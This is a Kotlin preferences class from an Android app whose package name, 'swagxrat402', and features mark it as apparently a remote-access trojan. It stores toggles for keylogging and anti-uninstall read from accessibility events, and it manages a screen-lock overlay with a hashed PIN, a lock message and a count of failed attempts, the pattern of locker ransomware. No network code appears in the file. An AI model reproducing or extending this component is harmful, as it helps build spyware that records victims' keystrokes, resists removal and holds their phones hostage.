package com.swagxrat402

import android.content.Context
import java.security.MessageDigest

object Prefs {
    private const val FILE = "xr402"

    @Volatile
    private var cached: Config? = null

    private fun config(ctx: Context): Config {
        cached?.let { return it }
        synchronized(this) {
            cached?.let { return it }
            val c = Config.load(ctx)
            cached = c
            return c
        }
    }

    fun getBool(ctx: Context, key: String, def: Boolean): Boolean =
        ctx.getSharedPreferences(FILE, Context.MODE_PRIVATE).getBoolean(key, def)

    fun setBool(ctx: Context, key: String, value: Boolean) {
        ctx.getSharedPreferences(FILE, Context.MODE_PRIVATE).edit().putBoolean(key, value).apply()
    }

    // dibaca dari event aksesibilitas tiap saat, jadi config di-cache sekali
    fun antiUninstall(ctx: Context): Boolean =
        getBool(ctx, "anti_uninstall", config(ctx).antiUninstall)

    fun keylog(ctx: Context): Boolean =
        getBool(ctx, "keylog", config(ctx).keylog)

    // lock overlay: PIN disimpan sebagai hash SHA-256, pesan + hitungan salah di prefs yang sama
    private fun prefs(ctx: Context) =
        ctx.getSharedPreferences(FILE, Context.MODE_PRIVATE)

    private fun sha256(s: String): String =
        MessageDigest.getInstance("SHA-256").digest(s.toByteArray())
            .joinToString("") { "%02x".format(it) }

    fun setPin(ctx: Context, pin: String) {
        prefs(ctx).edit().putString("lock_pin_hash", sha256(pin)).apply()
    }

    fun checkPin(ctx: Context, pin: String): Boolean {
        val h = prefs(ctx).getString("lock_pin_hash", null) ?: return false
        return h == sha256(pin)
    }

    fun hasPin(ctx: Context): Boolean =
        prefs(ctx).getString("lock_pin_hash", null) != null

    fun setLockMsg(ctx: Context, msg: String) {
        prefs(ctx).edit().putString("lock_msg", msg).apply()
    }

    fun lockMsg(ctx: Context): String =
        prefs(ctx).getString("lock_msg", "") ?: ""

    fun lockAttempts(ctx: Context): Int =
        prefs(ctx).getInt("lock_attempts", 0)

    fun setLockAttempts(ctx: Context, n: Int) {
        prefs(ctx).edit().putInt("lock_attempts", n).apply()
    }

    fun clearLock(ctx: Context) {
        prefs(ctx).edit()
            .remove("lock_pin_hash")
            .remove("lock_msg")
            .putInt("lock_attempts", 0)
            .apply()
    }
}
